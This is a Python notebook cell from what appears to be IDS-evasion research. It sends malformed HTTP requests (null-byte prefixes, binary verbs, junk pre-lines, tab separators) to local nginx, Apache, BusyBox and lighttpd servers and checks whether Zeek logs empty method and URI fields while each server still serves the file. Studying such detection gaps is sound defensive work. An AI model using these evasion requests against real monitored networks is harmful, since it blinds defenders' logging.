# ============================================================================
# Experiment 1b -- does the field-emptying attack SURVIVE a real server?
#
# The pilot showed Zeek 9.0.2 can be driven to log empty application-layer
# fields. This cell tests the missing half: are those same requests still
# acted on by a real web server? It sends each request to four servers on
# loopback (two general-purpose: nginx, Apache; two lenient embedded-style:
# BusyBox httpd, lighttpd), and for each records (a) whether the server
# returned the marker file (request was processed) and (b) what Zeek logged.
#
# Success criterion, fixed in advance: WORKING SILENT ATTACK = the server
# returned the marker AND Zeek logged empty method and uri for that
# connection. We also report requests the server rejects, and any that vanish
# from http.log entirely.
#
# Verified by Claude on Ubuntu 24.04 with Zeek 9.0.2, nginx 1.24, Apache
# 2.4.58, BusyBox 1.36.1, lighttpd 1.4.74. Reproduce on Colab; results were
# identical across all four servers (see the write-up).
# ============================================================================
import os, subprocess, socket, time, glob, shutil

# ---- installs (Colab) ----------------------------------------------------
subprocess.run("apt-get update -qq && DEBIAN_FRONTEND=noninteractive apt-get "
               "install -y -qq nginx apache2 busybox-static lighttpd tcpdump",
               shell=True, check=False)
if shutil.which("zeek") is None:
    # same Zeek install route as the Experiment 1 cell (OpenSUSE OBS repo)
    subprocess.run(
        'echo "deb http://download.opensuse.org/repositories/security:/zeek/xUbuntu_24.04/ /" '
        '> /etc/apt/sources.list.d/zeek.list && '
        'curl -fsSL https://download.opensuse.org/repositories/security:zeek/xUbuntu_24.04/Release.key '
        '| gpg --dearmor > /etc/apt/trusted.gpg.d/zeek.gpg && '
        'apt-get update -qq && apt-get install -y -qq zeek',
        shell=True, check=False)
    os.environ["PATH"] += ":/opt/zeek/bin"
ZEEK = shutil.which("zeek") or "/opt/zeek/bin/zeek"

# ---- web root + server configs -------------------------------------------
os.makedirs("/srv/web", exist_ok=True)
open("/srv/web/marker.txt","w").write("MARKER_OK_7F3A\n")
open("/tmp/nginx.conf","w").write(
 'worker_processes 1; daemon on; pid /tmp/nginx.pid;\n'
 'events { worker_connections 64; }\n'
 'http { access_log /tmp/n.acc; error_log /tmp/n.err; default_type text/plain;\n'
 '  server { listen 127.0.0.1:8080; root /srv/web; location / { try_files $uri =404; } } }\n')
open("/tmp/apache.conf","w").write(
 'ServerName localhost\nListen 127.0.0.1:8081\nPidFile /tmp/apache.pid\n'
 'ServerRoot /etc/apache2\nDocumentRoot /srv/web\nErrorLog /tmp/a.err\n'
 'LoadModule mpm_event_module /usr/lib/apache2/modules/mod_mpm_event.so\n'
 'LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so\n'
 'LoadModule mime_module /usr/lib/apache2/modules/mod_mime.so\n'
 'LoadModule dir_module /usr/lib/apache2/modules/mod_dir.so\n'
 'User www-data\nGroup www-data\nTypesConfig /etc/mime.types\n'
 '<Directory /srv/web>\n Require all granted\n</Directory>\n')
open("/tmp/lighttpd.conf","w").write(
 'server.document-root = "/srv/web"\nserver.port = 8083\nserver.bind = "127.0.0.1"\n'
 'server.pid-file = "/tmp/lighttpd.pid"\nserver.errorlog = "/tmp/l.err"\n'
 'mimetype.assign = ( ".txt" => "text/plain" )\nindex-file.names = ( "marker.txt" )\n')

# ---- start servers --------------------------------------------------------
for p in ("nginx","apache2","busybox","lighttpd"):
    subprocess.run(["pkill","-f",p], check=False)
time.sleep(1)
subprocess.Popen(["nginx","-c","/tmp/nginx.conf"])
apenv=dict(os.environ, APACHE_RUN_DIR="/tmp", APACHE_LOCK_DIR="/tmp", APACHE_LOG_DIR="/tmp",
           APACHE_RUN_USER="www-data", APACHE_RUN_GROUP="www-data", APACHE_PID_FILE="/tmp/apache.pid")
subprocess.Popen(["apache2","-f","/tmp/apache.conf","-D","FOREGROUND"], env=apenv,
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
subprocess.Popen(["busybox","httpd","-f","-p","127.0.0.1:8082","-h","/srv/web"],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
subprocess.Popen(["lighttpd","-D","-f","/tmp/lighttpd.conf"],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
time.sleep(3)

# ---- fixed request set (all target /marker.txt) --------------------------
MARKER=b"MARKER_OK_7F3A"
REQS=[("c01_normal",      b"GET /marker.txt HTTP/1.1\r\nHost: localhost\r\nUser-Agent: ua\r\n\r\n"),
      ("c02_lowercase",   b"get /marker.txt HTTP/1.1\r\nHost: localhost\r\nUser-Agent: ua\r\n\r\n"),
      ("c03_leadingjunk", b"\x00\x00\x00GET /marker.txt HTTP/1.1\r\nHost: localhost\r\n\r\n"),
      ("c04_fakepreline", b"NOISELINE\r\nGET /marker.txt HTTP/1.1\r\nHost: localhost\r\n\r\n"),
      ("c05_binaryverb",  b"\x01\x02\x03 /marker.txt HTTP/1.1\r\nHost: localhost\r\n\r\n"),
      ("c06_http09",      b"GET /marker.txt\r\n\r\n"),
      ("c07_tabsep",      b"GET\t/marker.txt\tHTTP/1.1\r\nHost: localhost\r\n\r\n")]

def send_one(port, raw):
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.settimeout(3.0)
    s.connect(("127.0.0.1",port)); lport=s.getsockname()[1]
    try:
        s.sendall(raw); buf=b""
        while True:
            try: d=s.recv(4096)
            except socket.timeout: break
            if not d or len(buf)>65536: break
            buf+=d
    finally: s.close()
    return lport, (MARKER in buf)

def parse_tsv(path):
    if not os.path.exists(path): return []
    fields=[]; rows=[]
    for line in open(path, encoding="latin1"):
        if line.startswith("#fields"): fields=line.rstrip("\n").split("\t")[1:]
        elif line.startswith("#"): continue
        else: rows.append(dict(zip(fields, line.rstrip("\n").split("\t"))))
    return rows

def run_server(name, port):
    rd=f"/tmp/hcap/{name}"; os.makedirs(rd, exist_ok=True)
    for f in glob.glob(rd+"/*"): os.remove(f)
    pcap=f"{rd}/cap.pcap"
    td=subprocess.Popen(["tcpdump","-i","lo","-U","-w",pcap,f"tcp port {port}"],
                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL); time.sleep(1.0)
    res=[]
    for label,raw in REQS:
        try: lport,served=send_one(port,raw)
        except Exception: lport,served=None,False
        res.append([label,lport,served]); time.sleep(0.15)
    time.sleep(1.0); td.terminate(); td.wait()
    subprocess.run([ZEEK,"-C","-r","cap.pcap"], cwd=rd,
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    conn={r["uid"]:r for r in parse_tsv(f"{rd}/conn.log")}
    hbp={}
    for h in parse_tsv(f"{rd}/http.log"):
        c=conn.get(h.get("uid",""))
        if c and "id.orig_p" in c: hbp[c["id.orig_p"]]=h
    print(f"\n=========  {name}  (port {port})  =========")
    print(f"{'case':16}{'served':7}{'method':8}{'uri':12}{'host':10}{'status':7}verdict")
    for label,lport,served in res:
        h=hbp.get(str(lport)); rec=h is not None
        m=h.get("method","") if rec else ""; u=h.get("uri","") if rec else ""
        ho=h.get("host","") if rec else ""; st=h.get("status_code","") if rec else ""
        empty=rec and m in ("","-") and u in ("","-")
        v=("WORKING SILENT ATTACK" if served and empty else
           "served, fields logged" if served and rec else
           "served, NO http record" if served else "rejected/not served")
        print(f"{label:16}{str(served):7}{m[:7]:8}{u[:11]:12}{ho[:9]:10}{st:7}{v}")

for n,p in [("nginx",8080),("apache",8081),("busybox",8082),("lighttpd",8083)]:
    run_server(n,p)
print("\nWORKING SILENT ATTACK = served AND Zeek logged empty method+uri.")
